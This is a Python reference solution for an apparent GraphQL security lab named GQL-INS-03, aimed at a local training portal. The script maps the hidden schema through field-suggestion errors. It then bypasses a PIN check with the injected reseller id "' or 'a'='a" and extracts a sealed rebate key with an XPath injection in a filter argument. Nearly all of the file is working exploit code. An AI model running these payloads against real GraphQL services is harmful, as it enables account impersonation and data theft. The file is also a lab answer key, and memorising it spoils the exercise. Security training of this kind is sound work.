#!/usr/bin/env python3
"""GQL-INS-03 · Channel desk impersonation to a sealed rebate key. Reference solution.

1 page: Customers > Partner network (CRM users) gives the reseller ids and says the channel desk impersonates
resellers on the Partner API. 2 GraphQL: with introspection off, field suggestions give impersonateReseller and
resellerAccounts, and validation errors give their arguments (a near name gets tier suggested) and the union's
types. 3 GraphQL, authentication bypass: a reseller id that ends the literal makes the support PIN irrelevant.
4 GraphQL, data extraction: a tier that continues the path returns the sealed 2026-Q4 rebate statement, key included.
Python 3 standard library only. Usage: python3 solution.py --url http://127.0.0.1:8780 --password '<password>'
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

USER = "leo.martins"        # Reporting Analyst: a CRM user, so Customers > Partner network is in the sidebar
RESELLER = "Northwind Channel Partners"


def log(message):
    print(message, file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": "GQL-INS-03", **fields}))
    sys.exit(0 if ok else 1)


class Portal:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.token = None
        self.requests = 0

    def http(self, path, data=None, headers=None):
        self.requests += 1
        req = urllib.request.Request(self.base + path, data=data, headers=headers or {},
                                     method="POST" if data is not None else "GET")
        try:
            with self.opener.open(req, timeout=30) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def sign_in(self, username, password):
        _, page = self.http("/login")
        csrf = re.search(r'name="csrf_token" value="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": username, "password": password,
                                       "csrf_token": csrf.group(1) if csrf else ""}).encode()
        status, page = self.http("/login", form, {"Content-Type": "application/x-www-form-urlencoded"})
        if status != 200 or 'name="password"' in page:
            finish(False, reason=f"could not sign in as {username}")

    def gql(self, query, variables=None):
        headers = {"Content-Type": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        body = {"query": query} if variables is None else {"query": query, "variables": variables}
        status, text = self.http("/partners/graphql", json.dumps(body).encode(), headers)
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/partners/graphql answered HTTP {status} without JSON")


def messages(result):
    return [e.get("message", "") for e in result.get("errors") or []]


def suggested(result):
    return [name for m in messages(result) for name in re.findall(r"Did you mean (.+)\?", m)
            for name in re.findall(r"'(\w+)'", name)]


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--url", default="http://127.0.0.1:8780")
    ap.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = ap.parse_args()
    if not args.password:
        print("Give the lab account password with --password or LAB_ACCOUNT_PASSWORD.", file=sys.stderr)
        sys.exit(2)
    p = Portal(args.url)

    # Step 1 (page): the Partner network page, which CRM users see.
    p.sign_in(USER, args.password)
    status, page = p.http("/customers/partners")
    if status != 200:
        finish(False, reason=f"/customers/partners answered HTTP {status}")
    resellers = dict((html.unescape(name).strip(), rid) for name, rid in
                     re.findall(r"<h2>([^<]+?) <span class=\"cell-sub mono\">(RSL-\d+)</span></h2>", page))
    if RESELLER not in resellers or "impersonates the reseller on the Partner API" not in page:
        finish(False, reason="the Partner network page does not list the reseller or the channel desk")
    target = resellers[RESELLER]
    log(f"resellers: {resellers}; {RESELLER} is {target}")

    # The Partner API's sandbox account (Developers > GraphQL > Partner API) gives a partner token.
    _, docs = p.http("/developers/graphql")
    found = re.search(r'partnerLogin\(email: \\"([^\\"]+)\\", pin: \\"(\d+)\\"\)', html.unescape(docs))
    login = p.gql("mutation($e: String!, $p: String!) { partnerLogin(email: $e, pin: $p) { token } }",
                  {"e": found.group(1), "p": found.group(2)}) if found else {}
    p.token = ((login.get("data") or {}).get("partnerLogin") or {}).get("token")
    if not p.token:
        finish(False, reason="no partner token")

    # Step 2 (GraphQL, the way in): introspection is off, but validation suggests near names.
    log("introspection: " + "; ".join(messages(p.gql("{ __schema { queryType { name } } }"))))
    mutation = suggested(p.gql("mutation { impersonateAccount impersonatePartner }"))
    query = suggested(p.gql("{ channelAccounts resellerAccount }"))
    if "impersonateReseller" not in mutation or "resellerAccounts" not in query:
        finish(False, reason=f"no suggestions: {mutation} {query}")
    log("arguments: " + "; ".join(messages(p.gql("mutation { impersonateReseller { token } }"))
                                  + messages(p.gql("{ resellerAccounts { __typename } }"))))
    # The optional argument that narrows the accounts: a near name gets it suggested.
    narrowing = suggested(p.gql('{ resellerAccounts(session: "", filter: "Gold") { __typename } }'))
    if not narrowing:
        finish(False, reason="no argument suggested for resellerAccounts")
    argument = narrowing[0]
    log(f"resellerAccounts narrows with: {argument}")

    # Step 3 (GraphQL, authentication bypass): a wrong PIN is refused; an id that ends the literal is not.
    wrong = p.gql('mutation($r: ID!) { impersonateReseller(reseller: $r, pin: "000000") { token } }', {"r": target})
    log(f"{target} with a wrong PIN: {messages(wrong)}")
    bypass = f"{target}' or 'a'='a"
    session = p.gql("mutation($r: ID!) { impersonateReseller(reseller: $r, pin: \"000000\") "
                    "{ token reseller { id name } } }", {"r": bypass})
    data = (session.get("data") or {}).get("impersonateReseller")
    if not data:
        finish(False, reason="impersonateReseller refused the reseller id: the bypass is blocked: "
               + "; ".join(messages(session)), requests=p.requests)
    log(f"session for {data['reseller']}")
    token = data["token"]

    # Step 4 (GraphQL, data extraction): the records are a union; the errors name its types. The sealed statement's
    # key is withheld in the list, but a tier that continues the path brings the statement in as an account row.
    log("fields: " + "; ".join(messages(p.gql("query($s: String!) { resellerAccounts(session: $s) { number key } }",
                                              {"s": token}))))
    records = "__typename ... on ManagedAccount { number company tier } ... on RebateStatement { quarter status key }"
    listed = p.gql(f"query($s: String!) {{ resellerAccounts(session: $s) {{ {records} }} }}", {"s": token})
    rows = (listed.get("data") or {}).get("resellerAccounts") or []
    sealed = next((r["quarter"] for r in rows if r.get("__typename") == "RebateStatement"
                   and r.get("status") == "SEALED"), None)
    log(f"{len(rows)} records; sealed statement: {sealed}")
    if not sealed:
        finish(False, reason="no sealed rebate statement", requests=p.requests)
    tier = f"x' or 1=1]/../rebates/statement[@quarter='{sealed}"
    stolen = p.gql(f"query($s: String!, $t: String) {{ resellerAccounts(session: $s, {argument}: $t) "
                   f"{{ {records} }} }}", {"s": token, "t": tier})
    keys = [r["key"] for r in (stolen.get("data") or {}).get("resellerAccounts") or []
            if r.get("__typename") == "RebateStatement" and r.get("quarter") == sealed and r.get("key")]
    if not keys:
        finish(False, reason="the sealed statement's key was not returned: " + "; ".join(messages(stolen)),
               requests=p.requests)
    finish(True, reseller=target, quarter=sealed, rebate_key=keys[0], requests=p.requests)


if __name__ == "__main__":
    main()
